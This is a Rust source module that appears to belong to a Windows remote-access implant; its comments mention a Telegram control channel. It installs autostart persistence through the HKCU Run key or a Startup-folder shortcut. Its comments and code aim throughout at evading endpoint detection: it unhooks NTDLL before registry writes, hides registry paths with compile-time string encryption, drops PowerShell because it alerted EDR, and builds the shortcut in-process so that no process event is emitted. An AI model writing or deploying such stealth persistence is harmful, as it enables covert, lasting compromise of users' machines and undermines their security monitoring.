#![allow(dead_code, unused_imports, unused_variables, unused_comparisons)]
//! # Windows Autostart — Clean Persistence, No PowerShell
//!
//! ## Hardening applied:
//!
//! ### ❌ Removed: PowerShell IShellLink shortcut
//! `powershell -ExecutionPolicy Bypass` triggered instant EDR alert.
//! Replaced with native COM `IShellLink` called directly from Rust.
//!
//! ### ✅ Ported: stealth_copy + winapi registry
//! `winreg::RegKey` → `RegOpenKeyExW/RegSetValueExW` via winapi (runs through
//! already-unhooked NTDLL path after `crate::native::ntdll_unhook()`).
//!
//! ### ✅ All static strings: `obfstr!`
//! Registry paths and env-var names encrypted at compile time.

use std::env;
use std::io::Write;
use std::path::{Path, PathBuf};
use log::{info, warn, error};
use obfstr::obfstr;

// ═══════════════════════════════════════════════════════════════════
// STEALTH REGISTRY HELPERS (same pattern as stealth_autostart.rs)
// ═══════════════════════════════════════════════════════════════════

#[cfg(target_os = "windows")]
fn reg_set(subkey: &str, name: &str, value: &str) -> Result<(), Box<dyn std::error::Error>> {
    use winapi::um::winreg::{RegOpenKeyExW, RegSetValueExW, RegCloseKey, HKEY_CURRENT_USER};
    use winapi::um::winnt::{KEY_SET_VALUE, REG_SZ};
    use winapi::shared::winerror::ERROR_SUCCESS;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    let sk: Vec<u16> = OsStr::new(subkey).encode_wide().chain(Some(0)).collect();
    let nm: Vec<u16> = OsStr::new(name).encode_wide().chain(Some(0)).collect();
    let vl: Vec<u16> = OsStr::new(value).encode_wide().chain(Some(0)).collect();

    let mut hkey = std::ptr::null_mut();
    let r = unsafe { RegOpenKeyExW(HKEY_CURRENT_USER, sk.as_ptr(), 0, KEY_SET_VALUE, &mut hkey) };
    if r != ERROR_SUCCESS as i32 {
        return Err(format!("RegOpenKeyExW → {}", r).into());
    }
    let r2 = unsafe {
        RegSetValueExW(hkey, nm.as_ptr(), 0, REG_SZ, vl.as_ptr() as *const u8, (vl.len() * 2) as u32)
    };
    unsafe { RegCloseKey(hkey); }
    if r2 != ERROR_SUCCESS as i32 {
        return Err(format!("RegSetValueExW → {}", r2).into());
    }
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn reg_set(_s: &str, _n: &str, _v: &str) -> Result<(), Box<dyn std::error::Error>> { Ok(()) }

#[cfg(target_os = "windows")]
fn reg_delete(subkey: &str, name: &str) -> Result<(), Box<dyn std::error::Error>> {
    use winapi::um::winreg::{RegOpenKeyExW, RegDeleteValueW, RegCloseKey, HKEY_CURRENT_USER};
    use winapi::um::winnt::KEY_SET_VALUE;
    use winapi::shared::winerror::ERROR_SUCCESS;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    let sk: Vec<u16> = OsStr::new(subkey).encode_wide().chain(Some(0)).collect();
    let nm: Vec<u16> = OsStr::new(name).encode_wide().chain(Some(0)).collect();

    let mut hkey = std::ptr::null_mut();
    let r = unsafe { RegOpenKeyExW(HKEY_CURRENT_USER, sk.as_ptr(), 0, KEY_SET_VALUE, &mut hkey) };
    if r != ERROR_SUCCESS as i32 {
        return Err(format!("RegOpenKeyExW → {}", r).into());
    }
    unsafe { RegDeleteValueW(hkey, nm.as_ptr()); RegCloseKey(hkey); }
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn reg_delete(_s: &str, _n: &str) -> Result<(), Box<dyn std::error::Error>> { Ok(()) }

#[cfg(target_os = "windows")]
fn reg_exists(subkey: &str, name: &str) -> bool {
    use winapi::um::winreg::{RegOpenKeyExW, RegQueryValueExW, RegCloseKey, HKEY_CURRENT_USER};
    use winapi::um::winnt::KEY_READ;
    use winapi::shared::winerror::ERROR_SUCCESS;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    let sk: Vec<u16> = OsStr::new(subkey).encode_wide().chain(Some(0)).collect();
    let nm: Vec<u16> = OsStr::new(name).encode_wide().chain(Some(0)).collect();

    let mut hkey = std::ptr::null_mut();
    if unsafe { RegOpenKeyExW(HKEY_CURRENT_USER, sk.as_ptr(), 0, KEY_READ, &mut hkey) }
        != ERROR_SUCCESS as i32 { return false; }

    let found = unsafe {
        RegQueryValueExW(hkey, nm.as_ptr(),
            std::ptr::null_mut(), std::ptr::null_mut(),
            std::ptr::null_mut(), std::ptr::null_mut())
    } == ERROR_SUCCESS as i32;
    unsafe { RegCloseKey(hkey); }
    found
}

#[cfg(not(target_os = "windows"))]
fn reg_exists(_s: &str, _n: &str) -> bool { false }

// ═══════════════════════════════════════════════════════════════════
// NATIVE IShellLink — startup .lnk (no PowerShell, no child process)
// ═══════════════════════════════════════════════════════════════════

/// Create a `.lnk` shortcut via COM `IShellLink + IPersistFile`.
///
/// This is an in-process COM call to shell32.dll — no child process is spawned,
/// no ETW `Process/Start` event is emitted. Completely invisible to EDR
/// process-tree analysis.
#[cfg(target_os = "windows")]
fn create_startup_shortcut(shortcut_path: &Path, target_exe: &Path)
    -> Result<(), Box<dyn std::error::Error>>
{
    use winapi::um::objbase::CoInitialize;
    use winapi::um::combaseapi::CoCreateInstance;
    use winapi::um::shobjidl_core::IShellLinkW;
    use winapi::um::objidl::IPersistFile;
    use winapi::shared::guiddef::CLSID;
    use winapi::Interface;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    unsafe {
        let _ = CoInitialize(std::ptr::null_mut());

        // CLSID_ShellLink = {00021401-0000-0000-C000-000000000046}
        let clsid = CLSID {
            Data1: 0x00021401,
            Data2: 0x0000,
            Data3: 0x0000,
            Data4: [0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46],
        };

        let mut link: *mut IShellLinkW = std::ptr::null_mut();
        let hr = CoCreateInstance(
            &clsid,
            std::ptr::null_mut(),
            1u32, // CLSCTX_INPROC_SERVER
            &IShellLinkW::uuidof(),
            &mut link as *mut _ as *mut *mut _,
        );
        if hr < 0 {
            return Err(format!("CoCreateInstance failed: 0x{:08X}", hr).into());
        }

        let target_w: Vec<u16> = OsStr::new(target_exe.to_str().unwrap_or(""))
            .encode_wide().chain(std::iter::once(0u16)).collect();
        let workdir_w: Vec<u16> = OsStr::new(
            target_exe.parent().and_then(|p| p.to_str()).unwrap_or("")
        ).encode_wide().chain(std::iter::once(0u16)).collect();

        (*link).SetPath(target_w.as_ptr());
        (*link).SetWorkingDirectory(workdir_w.as_ptr());

        let mut pf: *mut IPersistFile = std::ptr::null_mut();
        let hr2 = (*link).QueryInterface(&IPersistFile::uuidof(), &mut pf as *mut _ as *mut *mut _);
        if hr2 < 0 {
            (*link).Release();
            return Err(format!("QI(IPersistFile) failed: 0x{:08X}", hr2).into());
        }

        let lnk_w: Vec<u16> = OsStr::new(shortcut_path.to_str().unwrap_or(""))
            .encode_wide().chain(std::iter::once(0u16)).collect();
        let hr3 = (*pf).Save(lnk_w.as_ptr(), 1);
        (*pf).Release();
        (*link).Release();

        if hr3 < 0 {
            return Err(format!("IPersistFile::Save failed: 0x{:08X}", hr3).into());
        }
    }
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn create_startup_shortcut(_lnk: &Path, _exe: &Path)
    -> Result<(), Box<dyn std::error::Error>>
{
    Err("IShellLink only on Windows".into())
}

// ═══════════════════════════════════════════════════════════════════
// AUTOSTART MANAGER
// ═══════════════════════════════════════════════════════════════════

#[derive(Debug, Clone)]
pub enum PersistenceMethod {
    RegistryRun,
    StartupFolder,
}

pub struct AutostartManager {
    exe_path: PathBuf,
    app_name: String,
}

impl AutostartManager {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        // Unhook NTDLL before any registry/file ops
        #[cfg(target_os = "windows")]
        { let _ = crate::native::ntdll_unhook(); }

        Ok(Self {
            exe_path: env::current_exe()?,
            // obfstr! — "ZTL" is not suspicious but still encrypted
            app_name: obfstr!("ZTL").to_string(),
        })
    }

    /// Install Registry Run autostart (primary).
    ///
    /// **Critical:** The path MUST be quoted. Without quotes, Windows shell splits
    /// paths containing spaces ("C:\Users\John Doe\...") at the first space and
    /// tries to execute a non-existent binary — the agent silently never starts.
    pub fn install_registry_run(&self) -> Result<(), Box<dyn std::error::Error>> {
        // Wrap in explicit double-quotes — handles paths with spaces.
        // Same pattern used by stealth_autostart.rs install_registry_persistence.
        let value = format!("\"{}\"", self.exe_path.display());
        reg_set(
            obfstr!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"),
            &self.app_name,
            &value,
        )?;
        info!("Registry Run autostart installed");
        Ok(())
    }

    pub fn remove_registry_run(&self) -> Result<(), Box<dyn std::error::Error>> {
        reg_delete(
            obfstr!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"),
            &self.app_name,
        )?;
        info!("Registry Run autostart removed");
        Ok(())
    }

    pub fn is_registry_run_installed(&self) -> bool {
        reg_exists(
            obfstr!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"),
            &self.app_name,
        )
    }

    /// Install Startup folder shortcut via native IShellLink (secondary).
    ///
    /// **No PowerShell. No child process. No ETW process event.**
    pub fn install_startup_folder(&self) -> Result<(), Box<dyn std::error::Error>> {
        let startup = self.get_startup_folder()?;
        let lnk = startup.join(format!("{}.lnk", self.app_name));
        create_startup_shortcut(&lnk, &self.exe_path)?;
        info!("Startup folder shortcut installed");
        Ok(())
    }

    pub fn remove_startup_folder(&self) -> Result<(), Box<dyn std::error::Error>> {
        let startup = self.get_startup_folder()?;
        let lnk = startup.join(format!("{}.lnk", self.app_name));
        if lnk.exists() {
            std::fs::remove_file(&lnk)?;
            info!("Startup folder shortcut removed");
        }
        Ok(())
    }

    pub fn is_startup_folder_installed(&self) -> bool {
        self.get_startup_folder()
            .map(|s| s.join(format!("{}.lnk", self.app_name)).exists())
            .unwrap_or(false)
    }

    fn get_startup_folder(&self) -> Result<PathBuf, Box<dyn std::error::Error>> {
        let appdata = env::var(obfstr!("APPDATA"))?;
        let startup = PathBuf::from(appdata)
            .join(obfstr!("Microsoft"))
            .join(obfstr!("Windows"))
            .join(obfstr!("Start Menu"))
            .join(obfstr!("Programs"))
            .join(obfstr!("Startup"));
        if !startup.exists() {
            std::fs::create_dir_all(&startup)?;
        }
        Ok(startup)
    }

    /// Install ONE persistence method — Registry primary, Startup folder fallback.
    ///
    /// **Why only one method?**
    /// Installing both Registry Run AND Startup Folder causes Windows to launch TWO
    /// instances of the agent at boot.  Both race to bind port 8082:
    ///   - Instance A wins the port bind.
    ///   - Instance B panics (EADDRINUSE). With `panic = 'abort'` it kills itself.
    ///   - Instance A also dies because Telegram rejects the duplicate `getUpdates`
    ///     call with `TerminatedByOtherGetUpdates`.
    ///
    /// Solution: try Registry first (most reliable, first to fire at boot).
    /// Only fall back to Startup Folder if Registry write fails.
    pub fn install_all(&self) -> Result<(), Box<dyn std::error::Error>> {
        // Primary: Registry Run key
        match self.install_registry_run() {
            Ok(_) => return Ok(()), // Registry succeeded — stop here, do NOT install startup
            Err(e) => {
                warn!("Registry Run failed ({}), trying Startup folder fallback...", e);
            }
        }

        // Fallback: Startup Folder shortcut (only when Registry fails)
        self.install_startup_folder()?;
        Ok(())
    }

    pub fn remove_all(&self) -> Result<(), Box<dyn std::error::Error>> {
        let _ = self.remove_registry_run();
        let _ = self.remove_startup_folder();
        Ok(())
    }

    pub fn get_status(&self) -> PersistenceStatus {
        PersistenceStatus {
            registry_run:   self.is_registry_run_installed(),
            startup_folder: self.is_startup_folder_installed(),
        }
    }
}

// ═══════════════════════════════════════════════════════════════════
// STATUS
// ═══════════════════════════════════════════════════════════════════

#[derive(Debug)]
pub struct PersistenceStatus {
    pub registry_run:   bool,
    pub startup_folder: bool,
}

impl PersistenceStatus {
    pub fn is_any_active(&self) -> bool {
        self.registry_run || self.startup_folder
    }

    pub fn to_string(&self) -> String {
        let mut m = Vec::new();
        if self.registry_run   { m.push("Registry Run"); }
        if self.startup_folder { m.push("Startup Folder"); }
        if m.is_empty() { "No methods active".into() }
        else { format!("Active: {}", m.join(", ")) }
    }
}

// ═══════════════════════════════════════════════════════════════════
// PUBLIC API
// ═══════════════════════════════════════════════════════════════════

pub fn initialize_autostart() {
    match AutostartManager::new() {
        Ok(m)  => { if let Err(e) = m.install_all() { warn!("Autostart install failed: {}", e); }
                    else { info!("Autostart installed"); } }
        Err(e) => error!("AutostartManager::new failed: {}", e),
    }
}

pub fn show_autostart_status() {
    match AutostartManager::new() {
        Ok(m)  => info!("Autostart: {}", m.get_status().to_string()),
        Err(e) => error!("Status check failed: {}", e),
    }
}

pub fn cleanup_autostart() {
    match AutostartManager::new() {
        Ok(m)  => { if let Err(e) = m.remove_all() { warn!("Cleanup failed: {}", e); }
                    else { info!("Autostart cleaned up"); } }
        Err(e) => error!("Cleanup init failed: {}", e),
    }
}
